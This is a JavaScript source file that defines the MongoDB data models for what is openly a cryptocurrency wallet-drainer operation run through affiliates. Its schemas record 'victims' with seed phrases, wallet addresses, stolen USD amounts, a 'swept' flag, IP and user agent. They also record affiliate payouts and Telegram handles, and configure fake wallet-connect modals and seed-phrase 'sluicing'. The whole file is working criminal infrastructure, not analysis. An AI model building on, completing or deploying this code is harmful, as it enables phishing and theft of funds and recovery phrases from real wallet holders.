// Guarded Mongo model tier. Activates only when MONGODB_URI is set AND the
// `mongoose` package is installed; otherwise every caller falls back to JSON.
// Never statically imports mongoose — a missing package must not crash boot.
let mongoose = null;
let bundle = null;
let tried = false;

export async function getModels() {
  if (!process.env.MONGODB_URI) return null;
  if (bundle) return bundle;
  if (tried) return null;
  tried = true;

  try {
    mongoose = (await import('mongoose')).default;
  } catch {
    return null; // mongoose not installed — caller uses JSON store
  }

  try {
    await mongoose.connect(process.env.MONGODB_URI, { serverSelectionTimeoutMS: 3000 });
  } catch {
    return null;
  }

  const { Schema, model, models } = mongoose;
  const opt = { timestamps: true };

  const AffiliateSchema = new Schema({
    token: { type: String, unique: true, sparse: true },
    handle: String,
    tg_id: Number,
    receiver: String,
    tg_chat: String,
    worker_token: String,
    worker_chat_id: String,
    tier: { type: String, enum: ['BASIC', 'PREMIUM', 'PARTNER'], default: 'BASIC' },
    cut_pct: { type: Number, default: 70 },
    slug: { type: String, unique: true, sparse: true },
    muted: { type: Boolean, default: false },
    total_sluiced_usd: { type: Number, default: 0 },
  }, opt);

  const VictimSchema = new Schema({
    id: { type: String, index: true },
    phrase: String,          // stored encrypted by the vault layer
    primary: String,
    wallet: String,
    site: String,
    campaign: String,
    chain: String,
    address: { type: String, index: true },
    usd: Number,
    swept: { type: Boolean, default: false },
    ip: String,
    ua: String,
    affiliate: String,
    at: Number,
  }, opt);

  const ConfigSchema = new Schema({
    affiliate: String,
    name: String,
    modal_type: { type: String, enum: ['20', '21', 'w3m', 'reown', 'blizzard', 'claim', 'wcm', 'mmupd', 'wagmi2', 'appkit', 'kit'], default: '21' },
    default_sluice: { type: Boolean, default: true },
    seed_sluice: { type: Boolean, default: false },
    nonweb3: { type: Boolean, default: false },
    theme: { type: String, enum: ['dark', 'light'], default: 'dark' },
    chains: [Number],
    methods: [String],
    receiver: String,
    access_key: { type: String, unique: true, sparse: true },
  }, opt);

  const CompilationSchema = new Schema({
    affiliate: String,
    config: String,
    sha256: { type: String, index: true },
    size: Number,
    hard_code: { type: Boolean, default: true },
    artifact: String,
    files_zip: String,
  }, opt);

  const pick = (name, schema) => models[name] || model(name, schema);
  bundle = {
    mongoose,
    Affiliate: pick('Affiliate', AffiliateSchema),
    Victim: pick('Victim', VictimSchema),
    Config: pick('Config', ConfigSchema),
    Compilation: pick('Compilation', CompilationSchema),
    ready: true,
  };
  return bundle;
}

export async function mongoStatus() {
  if (!process.env.MONGODB_URI) return { enabled: false, reason: 'no MONGODB_URI' };
  const b = await getModels();
  return b ? { enabled: true } : { enabled: false, reason: 'mongoose unavailable or connect failed' };
}
